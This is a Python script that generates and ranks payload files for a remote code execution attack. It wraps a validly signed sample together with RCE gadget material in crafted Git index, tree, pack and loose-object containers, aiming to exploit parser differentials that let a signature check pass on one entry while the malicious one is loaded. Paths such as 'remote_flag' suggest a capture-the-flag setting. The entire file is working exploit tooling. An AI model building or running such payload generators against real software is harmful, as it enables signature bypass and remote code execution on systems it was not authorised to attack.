#!/usr/bin/env python3
"""Build a compact queue for Git index/object parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
import zlib
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-git-object-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown Git value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def path_text(text: bytes) -> bytes:
    return text.replace(b"\x00", b"~").replace(b"\n", b"/")[:3900] or b"empty"


def git_object(kind: str, body: bytes) -> bytes:
    return kind.encode("ascii") + b" " + str(len(body)).encode("ascii") + b"\x00" + body


def index_entry(path: bytes) -> bytes:
    path = path_text(path)
    fake_sha = hashlib.sha1(path).digest()
    stat = struct.pack(">10I", 1700000000, 0, 1700000000, 0, 1, 1, 0o100644, 1000, 1000, len(path))
    flags = min(len(path), 0x0FFF)
    rec = stat + fake_sha + struct.pack(">H", flags) + path + b"\x00"
    return rec + b"\x00" * ((8 - (len(rec) % 8)) % 8)


def git_index(paths: list[bytes]) -> bytes:
    body = b"".join(index_entry(path) for path in paths)
    unsigned = b"DIRC" + struct.pack(">II", 2, len(paths)) + body
    return unsigned + hashlib.sha1(unsigned).digest()


def git_tree(names: list[bytes]) -> bytes:
    body = bytearray()
    for name in names:
        entry_name = path_text(name).replace(b"/", b"_")[:240] or b"save"
        body.extend(b"100644 " + entry_name + b"\x00" + hashlib.sha1(entry_name).digest())
    return git_object("tree", bytes(body))


def git_pack_blobs(blobs: list[bytes]) -> bytes:
    out = bytearray(b"PACK" + struct.pack(">II", 2, len(blobs)))
    for blob in blobs:
        obj = git_object("blob", blob)
        size = len(obj)
        out.append(0x30 | (size & 0x0F))
        size >>= 4
        while size:
            byte = size & 0x7F
            size >>= 7
            out.append(byte | (0x80 if size else 0))
        out.extend(zlib.compress(obj))
    out.extend(hashlib.sha1(bytes(out)).digest())
    return bytes(out)


def make_git_container(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    texts = [fields_text(group, value_mode) for group in groups]
    if container_kind == "index_paths":
        return git_index([b"save/" + text for text in texts])
    if container_kind == "index_duplicate_paths":
        return git_index([b"save/state-" + path_text(text) for text in texts])
    if container_kind == "index_current_next_paths":
        names = [b"current/", b"next/", b"active/"]
        return git_index([names[idx % len(names)] + path_text(text) for idx, text in enumerate(texts)])
    if container_kind == "tree_paths":
        return git_tree([b"save-" + text for text in texts])
    if container_kind == "tree_duplicate_names":
        return git_tree([b"state-" + path_text(text) for text in texts])
    if container_kind == "loose_blob_zlib":
        return zlib.compress(git_object("blob", b"\n".join(texts)))
    if container_kind == "loose_commit_zlib":
        body = b"tree " + b"0" * 40 + b"\nauthor codex <c@d.ex> 0 +0000\ncommitter codex <c@d.ex> 0 +0000\n\n" + b"\n\n".join(texts)
        return zlib.compress(git_object("commit", body))
    if container_kind == "pack_blob_objects":
        return git_pack_blobs(texts)
    if container_kind == "concatenated_loose_objects":
        return b"".join(zlib.compress(git_object("blob", text)) for text in texts)
    if container_kind == "trailing_blob":
        first = texts[:1] or [b""]
        rest = b"\n".join(texts[1:] or texts[:1])
        return zlib.compress(git_object("blob", first[0])) + rest
    raise ValueError(f"unknown Git container kind {container_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"index_current_next_paths", "index_duplicate_paths", "tree_duplicate_names", "pack_blob_objects"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 1400
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_git_container(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = [
        "index_paths",
        "index_duplicate_paths",
        "index_current_next_paths",
        "tree_paths",
        "tree_duplicate_names",
        "loose_blob_zlib",
        "loose_commit_zlib",
        "pack_blob_objects",
        "concatenated_loose_objects",
        "trailing_blob",
    ]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "git_valid_then_rce_entries", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "git_rce_then_valid_entries", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "git_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "git_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest)], [("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "git_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest)], [(payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "git_full_inner_valid_then_rce_entries", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "git_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "git_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner)], [("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "git_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner)], [("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_git_object_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_git_object",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in Git DIRC index paths, tree names, loose zlib objects, and pack-like blobs to target Git parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_git_object_rank"] = idx
        rec["inner_git_object_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
